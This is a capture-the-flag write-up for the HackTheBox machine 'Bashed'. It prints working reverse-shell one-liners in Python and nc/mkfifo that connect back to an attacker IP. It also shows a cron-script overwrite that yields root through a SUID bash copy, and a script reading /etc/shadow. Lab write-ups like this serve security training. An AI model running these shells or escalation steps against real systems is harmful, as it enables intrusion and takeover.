# HackTheBox — Bashed

| Information | Details |
|-------------|---------|
| **OS** | Linux |
| **Difficulty** | Easy |
| **IP** | 10.10.10.68 |
| **Release** | 09 Dec 2017 |
| **Key Skills** | Webshell exploitation, Cron job abuse, Privilege escalation |

---

## Reconnaissance

### Nmap Scan

```bash
nmap -sC -sV -oA scans/initial 10.10.10.68
```

```
Nmap scan report for 10.10.10.68
Host is up (0.049s latency).
Not shown: 999 filtered ports
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Arrexel's Development Site
```

**Analysis:** Only port 80 is open — this is a web-focused machine. The server is Apache 2.4.18 on Ubuntu. The page title "Arrexel's Development Site" suggests this might be a developer's personal site, which could mean development tools or debug features are left accessible.

---

## Enumeration

### Web Application

Visiting `http://10.10.10.68` reveals a blog-style page about "phpbash" — a standalone semi-interactive web shell. This is a huge hint: the developer created phpbash and is likely using it on this server.

### Directory Brute Forcing

```bash
gobuster dir -u http://10.10.10.68 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html -t 50
```

```
/uploads (Status: 301)
/css (Status: 301)
/dev (Status: 301)
/js (Status: 301)
/images (Status: 301)
/php (Status: 301)
/scroll.html (Status: 200)
```

**Key finding:** The `/dev` directory is interesting. Given that the site is about a development tool (phpbash), this is highly likely to contain something useful.

### Exploring /dev

```
http://10.10.10.68/dev/
```

This directory listing reveals:
- `phpbash.min.php`
- `phpbash.php`

**Why this matters:** The developer left phpbash — a fully interactive web shell — in the `/dev` directory with directory listing enabled. This is a classic case of development tools being left in production.

---

## Exploitation

### Accessing phpbash

Navigating to `http://10.10.10.68/dev/phpbash.php` presents a full semi-interactive terminal running as `www-data`.

```bash
www-data@bashed:/var/www/html/dev# whoami
www-data

www-data@bashed:/var/www/html/dev# id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This gives us command execution as `www-data`, but it's limited — it's a web-based shell with no interactive features (no tab completion, no job control, no SSH-like experience).

### Upgrading to a Proper Shell

**Why upgrade?** A web shell is functional but limited. A real reverse shell allows us to use tools like `sudo`, `su`, and interactive programs. It also gives us a proper TTY.

```bash
# On attacker machine — start listener
nc -lvnp 4444

# On phpbash — execute reverse shell
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.X",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'
```

```bash
# Upgrade to interactive shell
python -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

Now we have a proper interactive shell as `www-data`.

---

## Privilege Escalation

### Enumeration

```bash
www-data@bashed:~$ sudo -l
Matching Defaults entries for www-data on bashed:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on bashed:
    (scriptmanager) NOPASSWD: /bin/bash
```

**Critical finding:** `www-data` can run `/bin/bash` as `scriptmanager` without a password. This means we can switch to the `scriptmanager` user instantly.

**Why this matters:** The `scriptmanager` user likely has different permissions than `www-data`. It may own files or have access to resources that `www-data` doesn't.

### Switching to scriptmanager

```bash
www-data@bashed:~$ sudo -u scriptmanager /bin/bash
scriptmanager@bashed:~$ whoami
scriptmanager
```

### Further Enumeration as scriptmanager

```bash
scriptmanager@bashed:~$ ls -la /
total 88
drwxr-xr-x  2 scriptmanager scriptmanager 4096 Dec  4  7:05 scripts
...
```

**Key finding:** The `/scripts` directory is owned by `scriptmanager`. Let's investigate.

```bash
scriptmanager@bashed:~$ ls -la /scripts/
total 16
-rw-r--r-- 1 scriptmanager scriptmanager  58 Dec  4  7:05 test.py
-rw-r--r-- 1 root          root           12 Dec  4  7:06 test.txt
```

Interesting observation:
- `test.py` is owned by `scriptmanager`
- `test.txt` is owned by **root**
- `test.txt` was modified 1 minute after `test.py`

This strongly suggests a **cron job running as root** that executes `test.py`.

```bash
scriptmanager@bashed:~$ cat /scripts/test.py
import os
os.system("cat /etc/shadow > /scripts/test.txt")
```

The script reads `/etc/shadow` and writes to `test.txt`. The fact that `test.txt` is owned by root confirms this is running as root.

**Why this is exploitable:** Since `scriptmanager` owns `test.py` and can write to it, we can replace the script content with our own command, and the root cron job will execute it.

### Exploiting the Cron Job

```bash
# Overwrite test.py with a reverse shell
scriptmanager@bashed:~$ echo 'import os; os.system("rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.X 5555 > /tmp/f")' > /scripts/test.py

# On attacker machine — start a new listener
nc -lvnp 5555

# Wait for cron to execute (runs every minute or so)
```

Alternatively, a simpler approach — copy bash with SUID:

```bash
scriptmanager@bashed:~$ echo 'import os; os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")' > /scripts/test.py

# Wait for cron execution, then:
scriptmanager@bashed:~$ /tmp/rootbash -p
root@bashed:~# whoami
root
```

---

## Flags

```
user.txt: <located in /home/arrexel/user.txt>
root.txt: <located in /root/root.txt>
```

---

## Key Takeaways

1. **Development artifacts in production** — The phpbash tool was left in `/dev/` with directory listing enabled. Always check for development directories, debug panels, and admin interfaces. They're often left accessible by mistake.

2. **Read the blog/content** — The website itself told us about phpbash. In CTFs and real engagements, the content on the target often contains hints about what's running. Read everything.

3. **sudo -l is always the first check** — Finding that `www-data` could run bash as `scriptmanager` was the key pivot point. Always check sudo permissions immediately.

4. **Cron job analysis** — The key observation was that `test.txt` was owned by root but `test.py` was owned by scriptmanager. This indicated a cron job running the script as root. Looking at file ownership timestamps and comparing them reveals automation patterns.

5. **Writable scripts executed by root** — This is one of the most common Linux privesc vectors. If a script is writable by you and executed by a higher-privilege user (via cron, systemd timer, etc.), you can escalate by modifying the script.

6. **Shell upgrades matter** — The initial phpbash shell was functional but limited. Upgrading to a proper reverse shell with TTY gave us the ability to use `sudo`, `su`, and other interactive tools that require a proper terminal.
